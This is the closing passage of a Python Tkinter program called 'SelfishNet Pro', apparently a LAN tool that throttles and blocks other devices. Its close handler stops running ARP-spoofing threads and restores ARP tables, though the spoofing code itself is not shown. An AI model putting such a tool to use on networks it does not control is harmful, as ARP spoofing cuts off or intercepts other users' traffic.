                f"Speed limit set to {speed} KB/s for:\n\n{device.get('hostname', 'Unknown')}\n{device['ip']}\n\nNote: Actual bandwidth limiting requires additional system configuration (tc on Linux or QoS on Windows)",
            )

        except ValueError:
            messagebox.showerror(
                "Invalid Input",
                "Please enter a valid speed limit (positive number in KB/s)",
            )

    def remove_speed_limit(self):
        """Remove speed limit for selected device"""
        mac = self.get_selected_device()
        if not mac:
            return

        device = self.devices.get(mac)
        if not device:
            return

        if mac in self.speed_limits:
            del self.speed_limits[mac]

        self.devices[mac]["speed_limit"] = "Unlimited"
        self.update_device_list()
        self.update_status(f"⚡ Speed limit removed for {device['ip']}", "#43a047")

    def show_context_menu(self, event):
        """Show right-click context menu"""
        # Select item under cursor
        item = self.tree.identify_row(event.y)
        if item:
            self.tree.selection_set(item)
            self.context_menu.post(event.x_root, event.y_root)

    def show_device_details(self):
        """Show detailed information about selected device"""
        mac = self.get_selected_device()
        if not mac:
            return

        device = self.devices.get(mac)
        if not device:
            return

        traffic = self.device_traffic.get(mac, {})

        details = f"""Device Information:
        
Name: {device.get('hostname', 'Unknown')}
IP Address: {device['ip']}
MAC Address: {device['mac']}
Vendor: {device.get('vendor', 'Unknown')}
Status: {device['status']}
Speed Limit: {device['speed_limit']}

Traffic Statistics:
Current Upload: {traffic.get('upload', 0)} KB/s
Current Download: {traffic.get('download', 0)} KB/s
Total Uploaded: {traffic.get('total_upload', 0) / 1024:.2f} MB
Total Downloaded: {traffic.get('total_download', 0) / 1024:.2f} MB
Total Data: {(traffic.get('total_upload', 0) + traffic.get('total_download', 0)) / 1024:.2f} MB"""

        messagebox.showinfo("Device Details", details)

    def copy_ip(self):
        """Copy IP address to clipboard"""
        mac = self.get_selected_device()
        if mac and mac in self.devices:
            ip = self.devices[mac]["ip"]
            self.root.clipboard_clear()
            self.root.clipboard_append(ip)
            self.update_status(f"📋 Copied IP: {ip}", "#1976d2")

    def copy_mac(self):
        """Copy MAC address to clipboard"""
        mac = self.get_selected_device()
        if mac:
            self.root.clipboard_clear()
            self.root.clipboard_append(mac)
            self.update_status(f"📋 Copied MAC: {mac}", "#1976d2")

    def update_status(self, message, color="#1976d2"):
        """Update status bar"""
        self.status_bar.config(text=message, bg=color)


def main():
    """Main entry point"""
    root = tk.Tk()
    app = SelfishNetPro(root)

    # Handle window close
    def on_closing():
        if app.blocked_macs:
            if messagebox.askokcancel(
                "Quit",
                f"You have {len(app.blocked_macs)} blocked device(s).\n\nUnblock all devices before quitting?",
            ):
                # Unblock all devices
                for mac in list(app.blocked_macs):
                    if mac in app.arp_spoofing_active:
                        app.arp_spoofing_active[mac].set()
                    app.blocked_macs.discard(mac)
                    if mac in app.devices:
                        threading.Thread(
                            target=app.restore_arp, args=(mac,), daemon=True
                        ).start()

                # Wait a bit for ARP restoration
                time.sleep(2)
                root.destroy()
        else:
            root.destroy()

    root.protocol("WM_DELETE_WINDOW", on_closing)

    # Center window on screen
    root.update_idletasks()
    width = root.winfo_width()
    height = root.winfo_height()
    x = (root.winfo_screenwidth() // 2) - (width // 2)
    y = (root.winfo_screenheight() // 2) - (height // 2)
    root.geometry(f"{width}x{height}+{x}+{y}")

    root.mainloop()


if __name__ == "__main__":
    print("=" * 60)
    print("SelfishNet Pro v3.0 - Advanced Network Management Tool")
    print("=" * 60)
    print("\n[IMPORTANT] This tool requires Administrator privileges")
    print("[INFO] Starting application...\n")

    main()
